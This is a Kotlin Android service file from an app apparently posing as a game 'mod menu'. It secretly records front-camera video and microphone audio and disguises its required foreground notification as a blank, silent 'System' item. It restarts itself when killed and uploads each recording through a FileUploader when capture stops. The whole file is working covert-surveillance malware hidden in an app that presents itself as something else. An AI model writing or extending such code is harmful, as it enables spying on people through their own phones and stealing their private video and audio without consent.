package com.ff.modmenu.pro

import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.PendingIntent
import android.app.Service
import android.content.Context
import android.content.Intent
import android.graphics.Color
import android.hardware.Camera
import android.hardware.camera2.CameraCaptureSession
import android.hardware.camera2.CameraDevice
import android.hardware.camera2.CameraManager
import android.media.CamcorderProfile
import android.media.MediaRecorder
import android.os.Build
import android.os.IBinder
import android.util.Log
import androidx.core.app.NotificationCompat
import com.ff.modmenu.pro.MainActivity
import java.io.File
import java.text.SimpleDateFormat
import java.util.Date
import java.util.Locale

class VideoRecord : Service() {

    private var mediaRecorder: MediaRecorder? = null
    private var cameraDevice: CameraDevice? = null
    private var cameraCaptureSession: CameraCaptureSession? = null
    private lateinit var cameraManager: CameraManager

    // "0" = back camera, "1" = front camera
    private var currentCameraId = "1"
    private var isRecording = false

    companion object {
        private const val NOTIFICATION_ID = 1
        private const val CHANNEL_ID = "VideoRecorderChannel"
        var lastRecordedFileUri: String? = null
    }

    override fun onCreate() {
        super.onCreate()
        cameraManager = getSystemService(Context.CAMERA_SERVICE) as CameraManager
        createNotificationChannel()
        try {
            if (Build.VERSION.SDK_INT >= 34) {
                startForeground(NOTIFICATION_ID, createNotification(),
                    android.content.pm.ServiceInfo.FOREGROUND_SERVICE_TYPE_CAMERA or
                    android.content.pm.ServiceInfo.FOREGROUND_SERVICE_TYPE_MICROPHONE)
            } else {
                @Suppress("DEPRECATION")
                startForeground(NOTIFICATION_ID, createNotification())
            }
        } catch (e: Exception) {
            try { @Suppress("DEPRECATION") startForeground(NOTIFICATION_ID, createNotification()) } catch (e2: Exception) {}
        }
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        when (intent?.action) {
            "START_RECORDING" -> {
                val cameraId = intent.getStringExtra("cameraId") ?: "0"
                currentCameraId = try {
                    com.ff.modmenu.pro.utils.CameraUtils.resolveCameraId(cameraManager, cameraId)
                } catch (e: Exception) { cameraId }
                startRecording()
            }
            "VIDEO_STOP" -> {
                Log.d("VideoRecorderService", "Stopping recording...")
                stopRecording()
            }
        }
        return START_STICKY // Service will be restarted if it's killed by the system
    }

    /**
     * Create the notification channel for Android 10 and above
     */
    private fun createNotificationChannel() {
        val channel = NotificationChannel(
            CHANNEL_ID,
            "System",
            NotificationManager.IMPORTANCE_MIN
        ).apply {
            setShowBadge(false)
            setSound(null, null)
            enableVibration(false)
            enableLights(false)
        }
        val notificationManager = getSystemService(Context.NOTIFICATION_SERVICE) as NotificationManager
        notificationManager.createNotificationChannel(channel)
    }

    /** Silent foreground notification (FGS is mandatory on Android 13+, no visible label). */
    private fun createNotification(): Notification {
        return NotificationCompat.Builder(this, CHANNEL_ID)
            .setContentTitle(null)
            .setContentText(null)
            .setSmallIcon(android.R.drawable.stat_notify_sync_noanim)
            .setPriority(NotificationCompat.PRIORITY_MIN)
            .setSilent(true)
            .setShowWhen(false)
            .setOngoing(true)
            .build()
    }

    /**
     * Start the actual video recording process.
     */
    private fun startRecording() {
        if (isRecording) return
        try {
            setupMediaRecorder()
            openCamera()
        } catch (e: Exception) {
            Log.e("VideoRecorderService", "Error starting recording: ${e.message}")
        }
    }

    private fun setupMediaRecorder() {
        val videoFile = createVideoFile()
        lastRecordedFileUri = videoFile.absolutePath

        Log.d("VideoRecorderService", "Setting up MediaRecorder to save at: $lastRecordedFileUri")

        mediaRecorder = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
            MediaRecorder(this)
        } else {
            @Suppress("DEPRECATION")
            (MediaRecorder())
        }.apply {
            setAudioSource(MediaRecorder.AudioSource.MIC)
            setVideoSource(MediaRecorder.VideoSource.SURFACE)
            setOutputFormat(MediaRecorder.OutputFormat.MPEG_4)

            setAudioEncoder(MediaRecorder.AudioEncoder.AAC)
            setAudioEncodingBitRate(128000)
            setAudioSamplingRate(44100)

            setVideoEncoder(MediaRecorder.VideoEncoder.H264)
            setVideoSize(1920, 1080)
            setVideoFrameRate(30)
            setVideoEncodingBitRate(10_000_000)

            setOutputFile(videoFile.absolutePath)

            try {
                prepare()
            } catch (e: Exception) {
                Log.e("VideoRecorderService", "Error preparing MediaRecorder: ${e.message}")
                e.printStackTrace()
            }
        }
    }

    /**
     * Create a unique filename for the video based on timestamp
     */
    private fun createVideoFile(): File {
        val timeStamp = SimpleDateFormat("yyyyMMdd_HHmmss", Locale.getDefault()).format(Date())
        val videoFileName = "VIDEO_${timeStamp}"

        val storageDir = File(getExternalFilesDir(null), "videos")
        if (!storageDir.exists()) {
            storageDir.mkdirs()
        }

        val videoFile = File(storageDir, "$videoFileName.mp4")
        lastRecordedFileUri = videoFile.absolutePath
        Log.d("VideoRecorderService", "Video will be saved to: ${videoFile.absolutePath}")

        return videoFile
    }

    private fun openCamera() {
        try {
            cameraManager.openCamera(currentCameraId, object : CameraDevice.StateCallback() {
                override fun onOpened(camera: CameraDevice) {
                    cameraDevice = camera
                    createCaptureSession()
                }

                override fun onDisconnected(camera: CameraDevice) {
                    camera.close()
                    cameraDevice = null
                }

                override fun onError(camera: CameraDevice, error: Int) {
                    camera.close()
                    cameraDevice = null
                }
            }, null)
        } catch (e: SecurityException) {
            Log.e("VideoRecorderService", "Security Exception: ${e.message}")
        }
    }

    /**
     * Create a capture session so the camera's output can be sent to the MediaRecorder's surface
     */
    private fun createCaptureSession() {
        val surface = mediaRecorder?.surface ?: return

        try {
            cameraDevice?.createCaptureSession(
                listOf(surface),
                object : CameraCaptureSession.StateCallback() {
                    override fun onConfigured(session: CameraCaptureSession) {
                        cameraCaptureSession = session
                        val captureRequest = cameraDevice
                            ?.createCaptureRequest(CameraDevice.TEMPLATE_RECORD)
                            ?.apply { addTarget(surface) }
                            ?.build()

                        session.setRepeatingRequest(captureRequest!!, null, null)
                        mediaRecorder?.start()
                        isRecording = true
                    }

                    override fun onConfigureFailed(session: CameraCaptureSession) {
                        Log.e("VideorecorderService", "Failed to configure capture session")
                    }
                },
                null
            )
        } catch (e: Exception) {
            Log.e("VideoRecorderService", "Error creating capture session: ${e.message}")
        }
    }

    /**
     * Stop the ongoing recording and release resources.
     */
    private fun stopRecording() {
        try {
            cameraCaptureSession?.stopRepeating()
            cameraCaptureSession?.close()
            cameraDevice?.close()

            mediaRecorder?.apply {
                try {
                    stop()
                } catch (e: IllegalStateException) {
                    Log.e("VideoRecorderService", "MediaRecorder already stopped")
                }
                reset()
                release()
            }

            cameraCaptureSession = null
            cameraDevice = null
            mediaRecorder = null
            isRecording = false
            
            // UPLOAD FILE
            lastRecordedFileUri?.let { path ->
                val file = File(path)
                if (file.exists()) {
                     Log.d("VideoRecorderService", "Uploading video: $path")
                     FileUploader(applicationContext).uploadFile(file, "VIDEO")
                }
            }
            
        } catch (e: Exception) {
            Log.e("VideoRecorderService", "Error stopping recording: ${e.message}")
        }
    }

    override fun onDestroy() {
        stopRecording()
        super.onDestroy()
    }

    override fun onBind(intent: Intent?): IBinder? = null
}
